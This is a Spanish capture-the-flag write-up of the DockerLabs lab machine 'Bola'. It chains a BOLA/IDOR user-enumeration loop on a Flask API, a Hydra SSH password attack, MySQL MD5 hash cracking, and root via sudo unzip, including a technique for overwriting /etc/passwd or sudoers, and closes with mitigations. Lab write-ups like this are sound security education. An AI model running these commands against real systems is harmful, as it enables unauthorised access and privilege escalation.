---
title: "Bola — DockerLabs"
author: "Julio Valcárcel"
date: 2026-12-03
dificultad: Medio
plataforma: DockerLabs
tags: [dockerlabs, api, bola, owasp, flask, mysql, sudo, unzip, privilege-escalation]
---

# Bola — DockerLabs

| | |
|---|---|
| **Máquina** | Bola |
| **Plataforma** | DockerLabs |
| **Dificultad** | Medio |
| **Autor del writeup** | Julio Valcárcel |

La máquina se llama *Bola* por un motivo: toda ella gira en torno a **BOLA — Broken Object Level Authorization**, la vulnerabilidad número uno del [OWASP API Security Top 10](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/). A partir de esa primera grieta en una API se encadena acceso por SSH, saqueo de una base de datos MySQL, un movimiento lateral y una escalada de privilegios abusando de `sudo`. 

La cadena completa es:

**BOLA (API) → SSH como `steven` → base de datos `secretito` → `baluadmin` → `sudo unzip` → `root`**

---

## 1. Reconocimiento

Lo primero, descubrir qué puertos expone la máquina. Un escaneo completo de puertos TCP:

```bash
nmap -p- --open --min-rate 5000 -n -Pn 172.17.0.2 -oN puertos.txt
```

```
PORT      STATE SERVICE
22/tcp    open  ssh
12345/tcp open  netbus
```

Dos puertos. Lanzo scripts por defecto y detección de versiones sobre ambos:

```bash
nmap -sC -sV -p22,12345 -n -Pn 172.17.0.2 -oN servicios.txt
```

```
22/tcp    open  ssh     OpenSSH 9.2p1 Debian 2+deb12u6 (protocol 2.0)
12345/tcp open  http    Werkzeug httpd 2.2.2 (Python 3.11.2)
|_http-title: Site doesn't have a title (application/json).
|_http-server-header: Werkzeug/2.2.2 Python/3.11.2
```

El puerto 12345 no es NetBus: es un servidor **Werkzeug**, es decir, una aplicación **Flask** en Python que además responde con `Content-Type: application/json`. Estamos ante una **API**.

---

## 2. Enumeración de la API

Al pedir la raíz, la API responde con un 404 y un mensaje en JSON:

```bash
curl -s -i http://172.17.0.2:12345/
```

```
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/2.2.2 Python/3.11.2
Content-Type: application/json

{
  "message": "User not found"
}
```

Ese `"User not found"` es muy revelador: la aplicación gira en torno a *usuarios*. Compruebo si ese mensaje es el manejador 404 genérico pidiendo una ruta inexistente cualquiera:

```bash
curl -s http://172.17.0.2:12345/rutaquenoexiste123
# {"message": "User not found"}
```

Es el 404 por defecto, así que toca descubrir los endpoints válidos. El nombre de la máquina (BOLA) y el mensaje apuntan directamente a un endpoint que recibe un **identificador de usuario**. Probando el patrón de API REST más habitual:

```bash
curl -s http://172.17.0.2:12345/user/1
```

```json
{"email": "alice@example.com", "id": 1, "username": "alice"}
```

Ahí está. El endpoint `/user/<id>` devuelve los datos de un usuario **sin comprobar ninguna autorización**: cualquiera puede acceder a cualquier objeto cambiando el ID. Eso es exactamente **BOLA / IDOR**.

### Explotando el BOLA: enumeración de usuarios

Recorro los identificadores para volcar toda la "base de datos" de usuarios:

```bash
for i in $(seq 1 25); do
  curl -s http://172.17.0.2:12345/user/$i | jq -r '.username // empty'
done
```

```
alice
bob
charlie
diana
edward
fiona
george
hannah
ian
julia
kevin
laura
michael
nina
oscar
paula
quinn
rachel
steven
tina
```

20 nombres de usuario. También existe un endpoint `/login` (POST) que valida únicamente el `username` sin contraseña real, pero el camino útil aquí es la lista de usuarios: es una lista de **nombres de usuario válidos** que podemos probar contra el único otro servicio expuesto, **SSH**.

> **Nota sobre el modo debug.** El servidor corre con Flask en `debug=True`, lo que deja expuesto el depurador interactivo de Werkzeug (`/console`). Es un fallo grave de configuración y una vía potencial de RCE si se obtiene el PIN; aquí no hace falta recorrer ese camino, pero conviene anotarlo como hallazgo.

---

## 3. Acceso inicial — SSH

Tengo 20 usuarios y un SSH abierto. El error de configuración más común es la **reutilización de la contraseña igual al nombre de usuario**. Pruebo cada usuario con su propio nombre como contraseña usando Hydra (`-e s` = *same as login*):

```bash
# userlist = los 20 usuarios enumerados por BOLA
hydra -L usuarios.txt -e s ssh://172.17.0.2
```

```
[22][ssh] host: 172.17.0.2   login: steven   password: steven
```

**`steven:steven`**. Dentro:

```bash
ssh steven@172.17.0.2
# password: steven
```

```
steven@fbcf13579572:~$ id
uid=1000(steven) gid=1000(steven) groups=1000(steven)
```

---

## 4. Post-explotación — base de datos MySQL

Reviso el historial de la shell de steven, un clásico que casi siempre deja pistas:

```bash
cat ~/.bash_history
```

```
mysql -u steven -psteven
...
sudo -l
```

Steven tiene credenciales de MySQL (`steven:steven`). Me conecto a la base de datos local:

```bash
mysql -u steven -psteven
```

```sql
SHOW DATABASES;
-- secretito
USE secretito;
SELECT * FROM usuarios;
```

```
+----+-----------+----------------------------------+
| id | usuario   | password                         |
+----+-----------+----------------------------------+
|  1 | alice     | 8bdffaa69d328c1d4ae3aeadc97de223 |
|  2 | bob       | d8578edf8458ce06fbc5bb76a58c5ca4 |
|  3 | charlie   | e99a18c428cb38d5f260853678922e03 |
|  4 | baluadmin | aa87ddc5b4c24406d26ddad771ef44b0 |
|  5 | diana     | e10adc3949ba59abbe56e057f20f883e |
+----+-----------+----------------------------------+
```

Contraseñas en **MD5**. Aparece un usuario que *no* estaba en la API: **`baluadmin`**, que además es un usuario real del sistema (lo confirmo en `/etc/passwd`). Crackeo su hash:

```bash
echo 'aa87ddc5b4c24406d26ddad771ef44b0' > hash.txt
hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
# o: john --format=raw-md5 --wordlist=rockyou.txt hash.txt
```

```
aa87ddc5b4c24406d26ddad771ef44b0:estrella
```

**`baluadmin:estrella`**.

---

## 5. Movimiento lateral — baluadmin

La contraseña de la base de datos coincide con la del usuario del sistema (reutilización de credenciales):

```bash
su baluadmin
# password: estrella
```

```
baluadmin@fbcf13579572:~$ id
uid=1001(baluadmin) gid=1001(baluadmin) groups=1001(baluadmin)
```

---

## 6. Escalada de privilegios — sudo unzip

Lo primero con el nuevo usuario, revisar los permisos de `sudo`:

```bash
sudo -l
```

```
User baluadmin may run the following commands on fbcf13579572:
    (ALL) NOPASSWD: /usr/bin/unzip
```

`baluadmin` puede ejecutar **`unzip` como root sin contraseña**. Busco archivos `.zip` interesantes por el sistema:

```bash
find / -name "*.zip" 2>/dev/null
```

```
/secretitosecretazo.zip
```

Ese archivo pertenece a root y no lo puedo leer como baluadmin… pero sí puedo descomprimirlo **con `sudo unzip`**, que se ejecuta como root:

```bash
sudo /usr/bin/unzip -o /secretitosecretazo.zip -d /tmp/loot
cat /tmp/loot/sorpresitajiji.txt
```

```
root:pedazodepasswordchaval
```

La contraseña de **root** en bandeja. Elevo a root:

```bash
su root
# password: pedazodepasswordchaval
```

```
root@fbcf13579572:~# id
uid=0(root) gid=0(root) groups=0(root)
```

**Root conseguido.** 🏴

> **Vía alternativa (GTFOBins).** El permiso `sudo unzip` es explotable incluso sin el zip de root: según [GTFOBins](https://gtfobins.github.io/gtfobins/unzip/), `unzip` corriendo como root puede sobrescribir ficheros privilegiados. Se podría preparar un `.zip` con un `/etc/passwd` modificado (o un drop-in en `/etc/sudoers.d/`) y extraerlo sobre `/` con `sudo unzip -o payload.zip -d /` para obtener root directamente. El camino del zip de root es el "previsto", pero conviene conocer la técnica genérica.

---

## 7. Resumen de la intrusión

| Fase | Vulnerabilidad | Explotación |
|------|----------------|-------------|
| Enumeración | API REST sin autenticación | `/user/<id>` filtra 20 usuarios |
| Acceso inicial | **BOLA** + credenciales débiles | `steven:steven` por SSH |
| Post-explotación | Credenciales en MySQL (MD5) | Crackeo → `baluadmin:estrella` |
| Movimiento lateral | Reutilización de contraseñas | `su baluadmin` |
| Escalada | `sudo NOPASSWD: unzip` | Extracción del zip con la pass de root |

## 8. Mitigaciones

- **BOLA:** validar que el usuario autenticado tiene permiso sobre el objeto solicitado en cada petición (`/user/<id>`), no exponer identificadores secuenciales y aplicar control de acceso a nivel de objeto.
- **Flask `debug=True`** jamás en producción: deshabilita el depurador y la consola de Werkzeug.
- **Credenciales:** nada de contraseña igual al usuario, nada de MD5 sin sal para almacenar contraseñas (usar bcrypt/argon2), y no reutilizar contraseñas entre la base de datos y las cuentas del sistema.
- **`sudo`:** evitar reglas `NOPASSWD` sobre binarios abusables como `unzip` (ver GTFOBins). Aplicar mínimo privilegio.
